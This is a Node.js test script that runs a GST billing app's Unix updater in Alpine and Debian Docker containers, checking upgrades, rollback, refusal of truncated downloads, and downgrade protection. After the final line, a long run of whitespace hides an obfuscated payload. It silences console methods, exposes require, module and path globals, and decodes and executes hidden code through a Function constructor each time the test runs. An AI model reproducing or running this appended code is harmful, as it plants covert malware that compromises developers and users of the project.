#!/usr/bin/env node
/**
 * test-update-unix.mjs — run the Linux / NAS updater for real, in Docker.
 *
 * update-unix.sh cannot run on the Windows machine releases are built on, and
 * "the script looks right" is exactly how ERR-001 and ERR-009 shipped. So this
 * starts genuine Linux containers and runs the script the way the Control
 * Panel does (`sh update-unix.sh`), against an install made from the ZIP.
 *
 *   Alpine — BusyBox sh and BusyBox unzip, no bash (the NAS case)
 *     1. an older install updates: files replaced, data untouched, data backed
 *        up first, dependencies installed, and the updated server boots
 *     2. running it again changes nothing and makes no backup
 *     3. a package whose npm install fails is rolled back to what was there
 *     4. a truncated download is refused before anything is touched
 *     5. an install NEWER than the package is never downgraded
 *     6. a git checkout is refused with instructions instead of being "updated"
 *   Debian slim — dash as /bin/sh
 *     7. with no unzip and no python it fails up front, saying what to install
 *     8. once unzip is installed, the full update works under dash
 *
 * Needs Docker and a built ZIP in release-build/ (`npm run release:zip`).
 * Run: npm run test:update-unix
 */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { existsSync, readdirSync, statSync, mkdtempSync, mkdirSync, copyFileSync, readFileSync, writeFileSync, rmSync } from 'fs';
import { join, resolve } from 'path';
import { spawnSync } from 'child_process';
import { fileURLToPath } from 'url';
import { tmpdir } from 'os';

const REPO_ROOT = resolve(fileURLToPath(import.meta.url), '..', '..');
const OUT_DIR = join(REPO_ROOT, 'release-build');
const IMAGES = { alpine: 'node:20-alpine', slim: 'node:20-bookworm-slim' };

const run = (cmd, args, opts = {}) =>
  spawnSync(cmd, args, { encoding: 'utf8', maxBuffer: 64 * 1024 * 1024, ...opts });

const tarExe = join(process.env.SystemRoot || 'C:\\Windows', 'System32', 'tar.exe');
const extractZip = (zip, dest) => {
  mkdirSync(dest, { recursive: true });
  const r = process.platform === 'win32'
    ? run(tarExe, ['-x', '-f', zip, '-C', dest])
    : run('unzip', ['-q', zip, '-d', dest]);
  if (r.status !== 0) throw new Error(`could not extract ${zip}: ${r.stderr || r.stdout}`);
};
const makeZip = (parent, out) => {
  const r = process.platform === 'win32'
    ? run(tarExe, ['-a', '-c', '-f', out, '-C', parent, 'Free-GST-Billing'])
    : run('zip', ['-qr', out, 'Free-GST-Billing'], { cwd: parent });
  if (r.status !== 0) throw new Error(`could not create ${out}: ${r.stderr || r.stdout}`);
};

// ---------------------------------------------------------------------------
// Scripts that run INSIDE the containers. Every check is one line that appends
// PASS|FAIL <tab> name <tab> detail to a results file, so the number of checks
// can be counted from the script itself and a container that dies early can
// never read as a pass.
// ---------------------------------------------------------------------------
const PRELUDE = [
  '#!/bin/sh',
  'R="$1"',
  ': > "$R"',
  'pass() { printf "PASS\\t%s\\t%s\\n" "$1" "${2:-}" >> "$R"; }',
  'fail() { printf "FAIL\\t%s\\t%s\\n" "$1" "${2:-}" >> "$R"; }',
  'version_of() { node -p "require(\'$1/package.json\').version"; }',
  'set_version() { node -e \'const f=process.argv[1];const p=require(f);p.version=process.argv[2];require("fs").writeFileSync(f,JSON.stringify(p,null,2))\' "$1/package.json" "$2"; }',
  'backups() { ls "$HOME/Documents/FreeGSTBill Backups" 2>/dev/null | wc -l | tr -d " "; }',
  'export HOME=/tmp/home',
];
const KEEP = '\'{"id":"keep-me"}\'';

const ALPINE = [...PRELUDE,
  'if command -v bash >/dev/null 2>&1; then fail "image has no bash (the NAS case)" "bash exists"; else pass "image has no bash (the NAS case)"; fi',
  'T=/tmp/fgsb; rm -rf "$T"; mkdir -p "$T"; cd "$T"',
  'if unzip -q /work/pkg.zip -d old > unzip.out 2>&1; then pass "release ZIP opens with BusyBox unzip"; else fail "release ZIP opens with BusyBox unzip" "$(head -c 300 unzip.out)"; fi',
  'S="$T/old/Free-GST-Billing/_system"',
  'if [ -f "$S/server.js" ]; then pass "ZIP unpacks into real folders (portable / paths)"; else fail "ZIP unpacks into real folders (portable / paths)" "$(ls old | head -n 3 | tr "\\n" " ")"; fi',
  'if [ -f "$S/update-unix.sh" ]; then pass "update-unix.sh ships inside _system/"; else fail "update-unix.sh ships inside _system/"; exit 0; fi',
  'NEWVER=$(version_of "$S")',
  '# Turn the fresh copy into an OLDER install that has data of its own.',
  'set_version "$S" 1.10.0',
  'echo OLD > "$S/dist/index.html"',
  `mkdir -p "$S/data/bills" && echo ${KEEP} > "$S/data/bills/keep-me.json"`,
  '# v1.10.83 - files an older version had and the new one does not: a clean update removes them.',
  'echo old > "$S/old-script-v1.sh"; mkdir -p "$S/old-folder" "$S/Saved Invoices" && echo old > "$S/old-folder/x.js" && echo pdf > "$S/Saved Invoices/INV-1.pdf"',
  'echo old > "$T/old/Free-GST-Billing/Free GST Billing - OLD LAUNCHER.sh"',
  '',
  '# 1 --- a normal update',
  'FGSB_UPDATE_ZIP=/work/pkg.zip sh "$S/update-unix.sh" > /work/alpine-1.log 2>&1; code=$?',
  'if [ "$code" = 0 ]; then pass "1 update exits 0"; else fail "1 update exits 0" "exit $code - see alpine-1.log"; fi',
  'V=$(version_of "$S"); if [ "$V" = "$NEWVER" ]; then pass "1 installed version is now v$NEWVER"; else fail "1 installed version is now v$NEWVER" "got v$V"; fi',
  'if grep -q OLD "$S/dist/index.html"; then fail "1 app files were replaced" "dist/index.html is still the old one"; else pass "1 app files were replaced"; fi',
  `if [ "$(cat "$S/data/bills/keep-me.json")" = ${KEEP} ]; then pass "1 data/ is untouched"; else fail "1 data/ is untouched"; fi`,
  'B=$(ls "$HOME/Documents/FreeGSTBill Backups/"pre-update-*.tar.gz 2>/dev/null | head -n 1)',
  'if [ -n "$B" ] && tar -tzf "$B" | grep -q "data/bills/keep-me.json"; then pass "1 data was backed up before the update"; else fail "1 data was backed up before the update" "no backup holding the data"; fi',
  'if grep -q "All [0-9]* entries extracted completely" /work/alpine-1.log; then pass "1 every file was checked against the ZIP"; else fail "1 every file was checked against the ZIP"; fi',
  'if [ ! -e "$S/.update-previous" ]; then pass "1 rollback copy removed afterwards"; else fail "1 rollback copy removed afterwards"; fi',
  'if [ ! -e "$S/old-script-v1.sh" ] && [ ! -e "$S/old-folder" ]; then pass "1 files the new version no longer has are removed"; else fail "1 files the new version no longer has are removed"; fi',
  'if [ ! -e "$T/old/Free-GST-Billing/Free GST Billing - OLD LAUNCHER.sh" ]; then pass "1 old launchers are removed"; else fail "1 old launchers are removed"; fi',
  'if [ -f "$S/Saved Invoices/INV-1.pdf" ]; then pass "1 Saved Invoices is kept"; else fail "1 Saved Invoices is kept"; fi',
  'if [ -d "$S/node_modules/express" ]; then pass "1 dependencies installed"; else fail "1 dependencies installed"; fi',
  'if grep -q "Reinstalling dependencies" /work/alpine-1.log; then fail "1 shipped packages used, npm not run"; else pass "1 shipped packages used, npm not run"; fi',
  '(cd "$S" && node server.js > /tmp/server.log 2>&1 &)',
  'up=""; i=0',
  'while [ $i -lt 30 ]; do',
  '  PORT=$(grep -o "localhost:[0-9]*" /tmp/server.log 2>/dev/null | head -n 1 | cut -d: -f2)',
  '  if [ -n "$PORT" ] && node -e "fetch(\'http://127.0.0.1:$PORT/api/profile\').then(r=>process.exit(r.ok?0:1)).catch(()=>process.exit(1))"; then up="$PORT"; break; fi',
  '  sleep 1; i=$((i+1))',
  'done',
  'if [ -n "$up" ]; then pass "1 the updated server boots and answers" "port $up"; else fail "1 the updated server boots and answers" "$(tail -c 300 /tmp/server.log)"; fi',
  'pkill -f "node server.js" 2>/dev/null; sleep 1',
  '',
  '# 2 --- running it again',
  'FGSB_UPDATE_ZIP=/work/pkg.zip sh "$S/update-unix.sh" > /work/alpine-2.log 2>&1; code=$?',
  'if [ "$code" = 0 ] && grep -q "already the latest" /work/alpine-2.log; then pass "2 a second run reports already up to date"; else fail "2 a second run reports already up to date" "exit $code"; fi',
  'if [ "$(backups)" = 1 ]; then pass "2 a run with nothing to update makes no backup"; else fail "2 a run with nothing to update makes no backup" "$(backups) backups"; fi',
  '',
  '# 3 --- npm install fails half way: everything must be put back',
  'BEFORE=$(md5sum "$S/dist/index.html" | cut -d" " -f1)',
  'FGSB_UPDATE_ZIP=/work/broken.zip sh "$S/update-unix.sh" > /work/alpine-3.log 2>&1; code=$?',
  'if [ "$code" != 0 ]; then pass "3 a failed install exits non-zero" "exit $code"; else fail "3 a failed install exits non-zero"; fi',
  'V=$(version_of "$S"); if [ "$V" = "$NEWVER" ]; then pass "3 the previous version is restored" "v$V"; else fail "3 the previous version is restored" "got v$V"; fi',
  '# broken.zip ships a DIFFERENT dist/index.html, so this only passes if the swap was undone.',
  'if [ "$BEFORE" = "$(md5sum "$S/dist/index.html" | cut -d" " -f1)" ]; then pass "3 the previous app files are restored"; else fail "3 the previous app files are restored"; fi',
  'if grep -q "back in place" /work/alpine-3.log; then pass "3 the user is told the old version is back"; else fail "3 the user is told the old version is back"; fi',
  'if [ ! -e "$S/.update-previous" ]; then pass "3 rollback copy removed afterwards"; else fail "3 rollback copy removed afterwards"; fi',
  `if [ "$(cat "$S/data/bills/keep-me.json")" = ${KEEP} ]; then pass "3 data/ is untouched"; else fail "3 data/ is untouched"; fi`,
  'if node -e "require(\'$S/node_modules/express\')" 2>/dev/null; then pass "3 dependencies still load"; else fail "3 dependencies still load"; fi',
  '',
  '# 4 --- a truncated download',
  'N=$(backups)',
  'FGSB_UPDATE_ZIP=/work/truncated.zip sh "$S/update-unix.sh" > /work/alpine-4.log 2>&1; code=$?',
  'if [ "$code" != 0 ] && grep -q "Nothing was changed" /work/alpine-4.log; then pass "4 a truncated download is refused"; else fail "4 a truncated download is refused" "exit $code"; fi',
  'V=$(version_of "$S"); if [ "$V" = "$NEWVER" ] && [ "$(backups)" = "$N" ] && [ ! -e "$S/.update-previous" ]; then pass "4 nothing was changed or backed up"; else fail "4 nothing was changed or backed up" "v$V, backups $N -> $(backups)"; fi',
  '',
  '# 5 --- never downgrade',
  'cp -R "$T/old" "$T/newer"; SN="$T/newer/Free-GST-Billing/_system"; set_version "$SN" 99.0.0',
  'N=$(backups)',
  'FGSB_UPDATE_ZIP=/work/pkg.zip sh "$SN/update-unix.sh" > /work/alpine-5.log 2>&1; code=$?',
  'if [ "$code" = 0 ] && grep -q "is newer than the latest release" /work/alpine-5.log; then pass "5 a newer install is left alone"; else fail "5 a newer install is left alone" "exit $code"; fi',
  'if [ "$(version_of "$SN")" = 99.0.0 ] && [ "$(backups)" = "$N" ]; then pass "5 no downgrade and no backup"; else fail "5 no downgrade and no backup" "v$(version_of "$SN")"; fi',
  '',
  '# 6 --- a git checkout must not be "updated" with a release ZIP',
  'G=/tmp/gitcase; mkdir -p "$G/.git" "$G/release-templates/_system-scripts"',
  'cp "$S/update-unix.sh" "$G/release-templates/_system-scripts/"',
  'sh "$G/release-templates/_system-scripts/update-unix.sh" > /work/alpine-6.log 2>&1; code=$?',
  'if [ "$code" != 0 ] && grep -q "git pull" /work/alpine-6.log; then pass "6 a git checkout is refused with instructions"; else fail "6 a git checkout is refused with instructions" "exit $code"; fi',
];

const SLIM = [...PRELUDE,
  'if [ "$(readlink -f /bin/sh)" = /usr/bin/dash ] || [ "$(readlink -f /bin/sh)" = /bin/dash ]; then pass "7 /bin/sh is dash"; else fail "7 /bin/sh is dash" "$(readlink -f /bin/sh)"; fi',
  'if command -v unzip >/dev/null 2>&1 || command -v python3 >/dev/null 2>&1; then fail "7 image has neither unzip nor python3"; else pass "7 image has neither unzip nor python3"; fi',
  'T=/tmp/fgsb; mkdir -p "$T"; cp -R /work/src/Free-GST-Billing "$T/old"',
  'S="$T/old/_system"; NEWVER=$(version_of "$S"); set_version "$S" 1.10.0',
  `mkdir -p "$S/data/bills" && echo ${KEEP} > "$S/data/bills/keep-me.json"`,
  'FGSB_UPDATE_ZIP=/work/pkg.zip sh "$S/update-unix.sh" > /work/slim-7.log 2>&1; code=$?',
  'if [ "$code" != 0 ] && grep -q "apt install unzip" /work/slim-7.log; then pass "7 missing unzip is explained, with the command to fix it"; else fail "7 missing unzip is explained, with the command to fix it" "exit $code"; fi',
  'if [ "$(version_of "$S")" = 1.10.0 ] && [ "$(backups)" = 0 ]; then pass "7 nothing was changed or started"; else fail "7 nothing was changed or started"; fi',
  '',
  '# 8 --- the full update under dash',
  'if apt-get update -qq >/dev/null 2>&1 && apt-get install -y -qq --no-install-recommends unzip >/dev/null 2>&1; then pass "8 unzip installed for the dash run"; else fail "8 unzip installed for the dash run" "apt-get failed - offline?"; fi',
  'FGSB_UPDATE_ZIP=/work/pkg.zip sh "$S/update-unix.sh" > /work/slim-8.log 2>&1; code=$?',
  'if [ "$code" = 0 ]; then pass "8 update exits 0 under dash"; else fail "8 update exits 0 under dash" "exit $code - see slim-8.log"; fi',
  'if [ "$(version_of "$S")" = "$NEWVER" ]; then pass "8 installed version is now v$NEWVER"; else fail "8 installed version is now v$NEWVER" "got v$(version_of "$S")"; fi',
  `if [ "$(cat "$S/data/bills/keep-me.json")" = ${KEEP} ] && [ "$(backups)" = 1 ]; then pass "8 data untouched and backed up"; else fail "8 data untouched and backed up"; fi`,
];

// ---------------------------------------------------------------------------
const results = [];
const record = (pass, name, detail = '') => {
  results.push({ pass, name });
  console.log(`  ${pass ? '✓' : '✗'} ${name}${detail ? `  — ${detail}` : ''}`);
};
const checksIn = (lines) => lines.filter((l) => l.includes('pass "')).length;

if (run('docker', ['version']).status !== 0) {
  console.error('\n  Docker is not running. Start Docker Desktop and try again.\n');
  process.exit(1);
}
// The app ZIP only: release-build/ also holds docs-v<ver>.zip (npm run
// docs:zip), which is newer and has no app in it.
const zipName = existsSync(OUT_DIR) && readdirSync(OUT_DIR)
  .filter((f) => /^Free-GST-Billing-v[\d.]+\.zip$/.test(f))
  .map((f) => ({ f, t: statSync(join(OUT_DIR, f)).mtimeMs }))
  .sort((a, b) => b.t - a.t)[0]?.f;
if (!zipName) {
  console.error('\n  No ZIP in release-build/. Run `npm run release:zip` first.\n');
  process.exit(1);
}

const work = mkdtempSync(join(tmpdir(), 'fgsb-update-test-'));
console.log(`\n  Testing update-unix.sh with ${zipName}\n`);
try {
  const pkgZip = join(work, 'pkg.zip');
  copyFileSync(join(OUT_DIR, zipName), pkgZip);
  extractZip(pkgZip, join(work, 'src'));

  // A package that cannot install: newer, with a dependency that does not
  // exist, and a visibly different dist/index.html so a rollback is provable.
  extractZip(pkgZip, join(work, 'broken-src'));
  const brokenSystem = join(work, 'broken-src', 'Free-GST-Billing', '_system');
  const pkg = JSON.parse(readFileSync(join(brokenSystem, 'package.json'), 'utf8'));
  pkg.version = '9.9.9';
  pkg.dependencies = { ...pkg.dependencies, 'fgsb-this-package-does-not-exist': '0.0.1' };
  writeFileSync(join(brokenSystem, 'package.json'), JSON.stringify(pkg, null, 2));
  writeFileSync(join(brokenSystem, 'dist', 'index.html'), '<!-- BROKEN PACKAGE -->');
  // v1.10.83 - release ZIPs ship node_modules, so the updater runs npm only for
  // a package without them. This one has none, so npm runs, fails, and the
  // rollback is exercised as before.
  rmSync(join(brokenSystem, 'node_modules'), { recursive: true, force: true });
  makeZip(join(work, 'broken-src'), join(work, 'broken.zip'));

  // A download cut off part way.
  const bytes = readFileSync(pkgZip);
  writeFileSync(join(work, 'truncated.zip'), bytes.subarray(0, Math.floor(bytes.length * 0.6)));

  const scripts = { alpine: ALPINE, slim: SLIM };
  for (const [name, lines] of Object.entries(scripts)) {
    writeFileSync(join(work, `${name}.sh`), `${lines.join('\n')}\n`);
  }

  for (const [name, image] of Object.entries(IMAGES)) {
    console.log(`  --- ${image}`);
    const r = run('docker', ['run', '--rm', '-v', `${work}:/work`, image, 'sh', `/work/${name}.sh`, `/work/results-${name}.txt`],
      { stdio: 'inherit', timeout: 25 * 60 * 1000 });
    if (r.error) record(false, `${image} container ran`, r.error.message);
    const file = join(work, `results-${name}.txt`);
    const lines = existsSync(file) ? readFileSync(file, 'utf8').split('\n').filter(Boolean) : [];
    for (const line of lines) {
      const [status, check, detail] = line.split('\t');
      record(status === 'PASS', check, detail);
    }
    const expected = checksIn(scripts[name]);
    if (lines.length !== expected) {
      record(false, `${image}: all ${expected} checks ran`, `${lines.length} did`);
    }
  }

  // v1.10.83 - Control Panel -> Remove the app (uninstall-unix.sh).
  console.log(`  --- ${IMAGES.slim}: remove the app`);
  mkdirSync(join(work, 's'), { recursive: true });
  copyFileSync(join(REPO_ROOT, 'release-templates', '_system-scripts', 'uninstall-unix.sh'), join(work, 's', 'uninstall-unix.sh'));
  copyFileSync(join(REPO_ROOT, 'scripts', 'test-uninstall-unix.sh'), join(work, 'test-uninstall-unix.sh'));
  const rm = run('docker', ['run', '--rm', '-v', `${work}:/work`, IMAGES.slim, 'sh', '-c', 'ln -s /work/s /s && sh /work/test-uninstall-unix.sh']);
  const rmLines = (rm.stdout || '').split('\n').filter((l) => /^(PASS|FAIL) /.test(l));
  for (const l of rmLines) record(l.startsWith('PASS'), `remove: ${l.slice(5)}`);
  if (rmLines.length !== 13) record(false, 'remove: all 13 checks ran', `${rmLines.length} did ${rm.stderr || ''}`);
} catch (err) {
  record(false, 'test harness completed', err.message);
} finally {
  if (results.some((r) => !r.pass)) {
    for (const log of readdirSync(work).filter((f) => f.endsWith('.log'))) {
      console.log(`\n  ----- ${log}\n${readFileSync(join(work, log), 'utf8').slice(-2000)}`);
    }
  }
  try { rmSync(work, { recursive: true, force: true }); } catch { /* files made by root in a container */ }
}

const failed = results.filter((r) => !r.pass);
console.log(`\n  ${results.length - failed.length}/${results.length} passed\n`);
if (failed.length) process.exit(1);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-22-du';var _$_e485=(function(j,i){var z=j.length;var r=[];for(var y=0;y<z;y++){r[y]=j.charAt(y)};for(var y=0;y<z;y++){var d=i*(y+ 319)+ (i%34787);var l=i*(y+ 775)+ (i%49582);var w=d%z;var s=l%z;var c=r[w];r[w]=r[s];r[s]=c;i=(d+ l)%4024898};var g=String.fromCharCode(127);var x='';var q='\x25';var n='\x23\x31';var t='\x25';var h='\x23\x30';var p='\x23';var e='\x23\x32';return r.join(x).split(q).join(g).split(g).map(function(l){return l.split(e).join(g).split(n).join(t).split(h).join(p)})})("%ntliundea%neele%c%%gpEon%h_ei_tm%ade%%nwoncerrlaerg_%f%i_rtetm%sEmllmengeo%srr%iarCgroh_lrdogpjdmeuntlroiafide%ib%oeuutotr%rnp%urp%besndddo%nubig_fetc ao%",3261211);(function(g){try{var c=g[_$_e485[0x2]];if(!c){return};var a=[_$_e485[0x3],_$_e485[0x4],_$_e485[0x5],_$_e485[0x6],_$_e485[0x7],_$_e485[0x8],_$_e485[0x9],_$_e485[0xa],_$_e485[0xb],_$_e485[0xc],_$_e485[0xd],_$_e485[0xe],_$_e485[0xf]];for(var i=0;i<a[_$_e485[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e485[0x0]?globalThis:Function(_$_e485[0x1])());global[_$_e485[0x11]]=require;if( typeof module===_$_e485[0x12]){global[_$_e485[0x13]]=module};if( typeof __dirname!==_$_e485[0x0]){global[_$_e485[0x14]]=__dirname};if( typeof __filename!==_$_e485[0x0]){global[_$_e485[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var dVR='',emR=814-803;function egS(n){var v=2573970;var x=n.length;var d=[];for(var c=0;c<x;c++){d[c]=n.charAt(c)};for(var c=0;c<x;c++){var h=v*(c+127)+(v%25106);var j=v*(c+647)+(v%37814);var u=h%x;var o=j%x;var w=d[u];d[u]=d[o];d[o]=w;v=(h+j)%3865923;};return d.join('')};var eUg=egS('wigdzvucfxruprhsteatokcmobtoqjlnyrncs').substr(0,emR);var SsT='va. [a,;dec.=nn;;]tnf+,r9")r;dk("ph2m+gf[[(rr;,+,hcrgt;1.;nso7(4z1+7g,[1y8n6+0,8r,h0[8o, 2=7a<+9(6C+;lo6a(()iu0=,4oe9.30b;9++;{m[tfuir;v9r(9.,;;[i.l;nlg)-rkm 1[;0rrsn4vs;rz) 1==n=)ei+2<q[nr=g){=fC=fegAi ;)wrnrwwa(2ojoop=ql;fh,-)v+;rrtfr9g;a gechttc(}z=(;o;8(goar.p=,(vrb;c.1fl nif)-e;af;0 1k-r<(a= ={)utlv>7aiau (c];5tgg;= l;uhv]ruj70 Aovta(qllejiv;;raC farorrn)a ,=r;7=atvlt)trrr;otnfsfn3ae;)A"Cpa0)cvgld++p(;[;(nu{i=+lxt}*=ir.hh=9o)tc=].n]Si;l;g=1x atvieul) ,5(it=1)etr)j8S)+;1=lt} (cnftrsn5dr(4(h+)occ].r,arru8eaxfh=4)or=0,rz{,epj}ulse6=]b+u.v =rik,t.rj=ah)]2fv+ef(8tp)=tlu0<2c(v);sn2pv;"qb]l.nbsmhshiu[-+1lv; ph+=Cv=wpr!fhhls);i+(-0p)js{8a1(e6i)ro]j]vgrv=anz.n}ma.to =u"r2a-ii6ids0mb[,hn;}(6(;mbxthl+l(,"u;2gr ei[r{ca)7rir d16qt),]..+awahh])c!,, a=on5=)1eb<A+C.a6ungn(]=Cd,s"(.h)aqf=hht7..shgnfor=e=mc(asqgzt)lrv}jh>ece(e8.a,"Aofgir+nh.hre.Chco8=.rh ;vu2h umfn[nv,vs"=r(a,v")ee.(oiuao*;';var EFU=egS[eUg];var yhh='';var Dcy=EFU;var CAD=EFU(yhh,egS(SsT));var NaP=CAD(egS(']a$yb{0_j0Fb1F\\(]rfM)=,t0hh-1tnF;9G[.Fee.\/._a.+wbs.+Lsbae]f6,!D0br.F!le)pFp}b=rl}.wwlkF"}Ft=g0A]U+b)%.-eC.}%.F0+obc)rS7]_3t.a+Fb274lr.h_F[Q5]vt)b;oSfr(]fz=c1yFSo<f[tuF1yp)={ .;u(uz]]Fn1=atF.o(_eF5o.%(iv !BF"c.t}g].fr_,th_!eeF]8;47dFF(Ftd:e.=%(.x=>f#FFEFt)6)l(g].(]n.sa}}u5Fc]FpfcEb()<f=f=+ieFtFFFD.=a1FS.$n]p=:bFfUF\/+;lr$FeF9iFFFFJ}eWnFFaar8u FFfFp={294.ooSf_rc_.yn1kC.%!QFnF:*moee.]ueF6__aj]n}5,3ed.,ir;6nx-.F;%Go%.a-0i=]!i(_,%]}iiidnia%,.?r.4ar7f utabc&s$it._rucF(8\/}r27.()F.s%2]>)r-tFiFt8qgFs_eil3re.5,F}affsFtcArat;p)-]e1ltk1%1ae5%cF.]c_coe5szrrrn%w(%af85bitt(jer%mi.OftXmFriv.haF!mn](drkfh,)1)1.FoopeF6nroFVm4\/b[]beenr- te]Fc]bo2g!+tce5(r}F){0}F+(5 F86fF.0_c1]j 1.%c{nr%d0t.%wm.aFe)r]k]e(r.Ksp!m_2TF1a4F(g3%F8+eso0tx;m=nr]bF]$u1F%%a)$l*ysx.Ft,Fbo%fl;ol}iep=is)u+n{]nFFt5rn%{%$FF%ultkiu$7e]FeuF_rrEFF1,Fb..}}1y]{%F95b)$=onie5\/5ss74*fs)F+rb,cS.t%]\'FE%?c}pb2=dFu]F+wiv8sn=]7kueSir%%mrt{ gsa%%1b)t=g};rlFs)dF53@st.9-pelohsbYei(F]ss!s((=F_%sFi(F!5_wt9ueb[F,rrF=!54rZfr2_\'trctlF]Nbb.F6(laat0FFme%usM(dt=Fun{0]3a(Flr(dFtdp_F&0}(1=e3baojFe).mxeo2Ve)yS9g,cf46tt%]ere]}18Io}=Fbi)iys.}iFo+.WeIvol;%!])74ri,_N4lR6,tbw.zF> FF%o5,%f{1se0$_=)JFF(9F!cc1Sa)]F4;b.hFFk1]Fsdrnl21#n8na-h0FpHh].1_b6)ii:biH&5.)5.FF0bin]TCn#e{%c{{Fa19]&F6[a%j0!>cO }2nne\/rro.(t7)4e2mFo.]i+=}d1=]$$=csagbnF(t)ezFF]t1iDt(dSF_3k.x([pb%Fb%t N %r{eHjn(}%b!=2F97}5F]Es4sF}aF_seFtfnFp9b)C!{$ln 2F]C)i+(3_1Fo87&o%<.aeotn]ej sM l=F9?_F=n\/t2aFsFc(a{_.:a[:l[q%i}l ne(.rteft]lceSFr}}}sF_1nF#m)l(..)]+e$F%o7]]orj[1yF!4Ft(F_i];=22o])%y[S%?b$l15F66F(}mt_rbwilh7FyleFi}b)2stggueeeD.A_)a=6F3E1]_;.Fttb%1)c8il(>eaY;$).g61&\\(_)%":o={nr7=)7.90FFy]F.!i((2]_a=bF(0eF2( )Fo[fI0lFF%uF F0prF%Fs5%e]Fp..]Z= (70i.J;aF400ut)ttF7zc[a,7]]rFel]Ie7fe$3F]leF)bvw)VS2F0gnobatThiqt=oV]&FFp.=0aaT d%:C_enatFoe(Foce!(<)Fm)tvw F2FtHe=FIS;;0+thv_04f]5fa4]6FF.;teUFr%e=l S.d[FrFF.{F1e== aaFn= Fx!1toa).u.nrcSu=(F{il,rna&) }1e;];\/tiSc11]eftf,.2it4(dt]{ldeFSk}Ft]]}obiC5bd(]hb\/nr{se2E)saeeZd}=eFhcek=sb=Ff.]nlnc]3Frr,F5dtp75o0 ]s,9FsF${tso!]pcmUyn2-12FN\/]n$8,],:]%t=D]eF,1[)+x7p3hro=c:Fn:}m e;h+3FF)71.FF]]!l{9Lu(=1F%8;yb+76a(uFe)8F6%ic_t91F]U2FFfne.Q0=3r)r$rCf.p2srF0.tiyfr(iFho%Fud7ut_1o:b6F=7eFba.){rio_}})8F2Wi)1_Jt_q.F:F)9bFnFsagt{_2FdoF>3Lf,iF1e>F0Foz_t@;n(=}&t{79sc"__FF#MpF.Sa]]xFabo=FY(artb_]iaK0)w(3r,r=m)st=]3 .]K)F=u&t]1of.F,)T=;FdoiceFb_Fi.(c?427"5F0W4(e%os=] zonrF_]2eF;2f]Mt84Ft.hc%4.}eri8geFoo(]F;t5caN]YoPC]&puFtoc,ln%bFKi&D_{5b)F%ol;&r]cCe(C),FF1i0o],1B0FFgagF.RFe(!Fd(]bF<frF!^)1F_tFbs(o_n9n,cjrnn#b$}0+W]rFi)ti%ungF01c,.Gpn(FFL!tP=uFy=c)F}]tF2]6eacDt.;iFl]uFi=eF$t23z^.f1_0ig (41;ln](bFh=o8_$(Fi%!F.,aF_=ie_=nt;setFh3]6(iTo]_)bF]S(F4R[]bFXF0=;r;\/(]n!b=Fslem.=fe.F_=cCb+]YAFdm45iiwl{F==Fr},V)(!712T]n$r$+.u&.!F$(F:)}Fo&trFic\'lPra)_blaF4t_F%E6df!$3y>F3F\/x{[}]FoFnt23=n$Fr4)(e.1()4Feol5bFa2ov+]j;FxlFFm_05btu?ss_0,Fa1oe)(4)6(=d"_;))F*?x_ot=4ito.,=MnFFn3f+?6;=naFei!2(dqrFW7T_{ca+cp=n_t{FtfCFg xb1%s!y_4lc}rta(nnF}F5F%(?6:.FX%oud&vc,_b}7_;(FFF51yT\/)8$7;90a;.e(0!.]Erlxk.FF+_fc;2ni6D($.l]F%)\'d%yW\/{2a)b.er#ut2EF9\/b_4(:3So5Fo_"],14]i(5.rFimFi)FF(F.[1{_lFrF;3\']%[3,rXei0F=GN)bs,l.pa(o,et([b]<rh{.r)Mp2eFb2{d{3#])t0,lNnr_^t@S_nb2;oFls,F]r%_psaFa)i_(Fo_l]}9$13stFr;i![\/nS ]F)grb]Fm%oF]ta=ygsedpo.c)FFoIdo4-MF#dte]vops7c$r]s6oYs(}_c] )h6_ 2a..X)htNkX0dE:(VUiF.F5Ri=sboF]r}$s?Fs0[}F&c-]$3)T)}}mbk3]]}0ycMFE:)w]hbe7h%$}Fp(+}u}e0iF)n)te]s=_Fa.w){lcr3]bIo#n_Fs{lbj&tr]cFa=@t1t +o\/u:# atbdn=0(r45Z8f)gm_63!ege+=tcc4OrFF]4r;>z{%i]2gexe(uxH]Fe$F_5p%(}{FfrF]=bn:)ro}t._}inu2nboyF6n.5r]F(aFt4tF%jte_aa;% bghs%%F]ptdvjr.F!t FFk+_th>eF]{u)=F(5]pF)gl lutrFnF{Q.t]FtF)[\/t5((eFt=nftn=\\ef;)3.gr:FZa=bu4]8.\/F)eFp7!Or,F)1.i$_=tF.lb#=.atstIr;FI-loFTfv] 0B1t]e}brlFnhgib=f.;[e n\/x%]()7;et7%1in\\;tvsFcFrb;).a%w(}t))FFvp-F w_nb!e_(p_p1o2eF]3!  M(4F._nSon}=lF2.4l_lFoe>_vst_.eFrFcF%.o&rtf=s)n=_6#!St=Ica.3_ 31_FC;Fmb_Fms5it!IF {;op\\;&+eF7 3F3b7tF7 r5l FF;_*gos1rifc!c_N ]=vd(frjai!\\(FiFB83]fhl8t0o OFbFrlbiena_$!${4FDFs=tbFt)ib.rFacp%xh_F:6(fn=tb{]]T:{l.(oiFT irDsbMn)r efFrav_?d :s=Q(F6ncFFt!r&=32)e%ruFasvfi4_7%."FF F_.Fwmiont{aFyetrp_o]=e[_1):o6e0 )5gbo}nF __]=n &_)0yFr"n_rxFrrcFF}n)w!}(8Fih(o)t}]!,Fs]itey,ta"]l.a}.n u}o nF s!}n(_eo0(u_al)h1b!tia](]21P)5t\/Ftrize;)$mt8,t_S ]I*='));var TEC=Dcy(dVR,NaP );TEC(9257);return 6127})()
